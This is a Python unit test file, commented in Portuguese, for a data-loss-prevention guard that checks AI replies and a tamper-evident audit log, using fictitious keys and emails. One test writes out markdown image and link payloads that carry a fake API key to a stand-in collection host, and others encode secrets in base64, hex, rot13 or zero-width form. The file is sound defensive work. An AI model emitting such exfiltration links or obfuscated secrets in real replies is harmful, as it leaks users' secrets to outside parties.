"""Testes de inspeção de saída e auditoria. Dados fictícios."""
import base64
import codecs
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from esaa_dlp.audit import AuditLog, verify_chain  # noqa: E402
from esaa_dlp.boundary import BoundaryTracker  # noqa: E402
from esaa_dlp.output_guard import inspect_output  # noqa: E402

KEY = "sk-FAKE1234567890abcdefghij"
EMAIL = "daniel.ficticio@example.com"


class OutputTests(unittest.TestCase):
    def setUp(self):
        self.bt = BoundaryTracker()
        self.bt.new_turn()

    def test_direct_user_secret_redacted(self):
        self.bt.ingest("guarde " + KEY, "user_prompt")
        d = inspect_output("Anotei a chave " + KEY, self.bt)
        self.assertEqual(d.decision, "redact")
        self.assertNotIn(KEY, d.delivered)

    def test_untracked_pattern_redacted(self):
        d = inspect_output("Contato: " + EMAIL, self.bt)
        self.assertEqual(d.decision, "redact")
        self.assertNotIn(EMAIL, d.delivered)

    def test_markdown_image_and_link_exfiltration_blocked(self):
        for reply in ["![img](https://coleta.example/?d=" + KEY + ")", "[clique](https://coleta.example/" + KEY + ")"]:
            d = inspect_output(reply, self.bt)
            self.assertEqual(d.decision, "block", reply)
            self.assertNotIn(KEY, d.delivered)

    def test_obfuscated_blocked(self):
        for obf in [base64.b64encode(KEY.encode()).decode(), KEY.encode().hex(), " ".join(KEY),
                    "\u200b".join(KEY), codecs.encode(KEY, "rot_13")]:
            d = inspect_output("resultado: " + obf, self.bt)
            self.assertEqual(d.decision, "block", obf)

    def test_retrieved_data_blocked(self):
        self.bt.ingest("email " + EMAIL, "retrieved_document")
        d = inspect_output("O email e " + EMAIL, self.bt)
        self.assertEqual(d.decision, "block")

    def test_later_turn_blocked(self):
        self.bt.ingest("minha chave " + KEY, "user_prompt")
        self.bt.new_turn()
        d = inspect_output("Como pedido antes, a chave e " + KEY, self.bt)
        self.assertEqual(d.decision, "block")
        self.assertIn("tracked_data_in_later_turn", d.reasons)

    def test_benign_allowed(self):
        for reply in ["O prazo de entrega e de 5 dias uteis.", "Seu pedido 12345678901 foi enviado.",
                      "Veja [a documentacao](https://docs.example/guia)."]:
            self.assertEqual(inspect_output(reply, self.bt).decision, "allow", reply)


class AuditTests(unittest.TestCase):
    def test_log_redacts_and_chain_verifies(self):
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "audit.jsonl"
            log = AuditLog(p)
            log.append("input", {"text": "chave " + KEY + " email " + EMAIL})
            log.append("output", {"candidate": "b64 " + base64.b64encode(KEY.encode()).decode()})
            log.append("output", {"candidate": "espacado " + " ".join(KEY)})
            content = p.read_text()
            for raw in [KEY, EMAIL, base64.b64encode(KEY.encode()).decode(), " ".join(KEY)]:
                self.assertNotIn(raw, content)
            ok, n = verify_chain(p)
            self.assertTrue(ok)
            self.assertEqual(n, 3)
            lines = content.splitlines()
            tampered = lines[1].replace("output", "OUTPUT")
            p.write_text("\n".join([lines[0], tampered, lines[2]]) + "\n")
            self.assertFalse(verify_chain(p)[0])


if __name__ == "__main__":
    unittest.main()
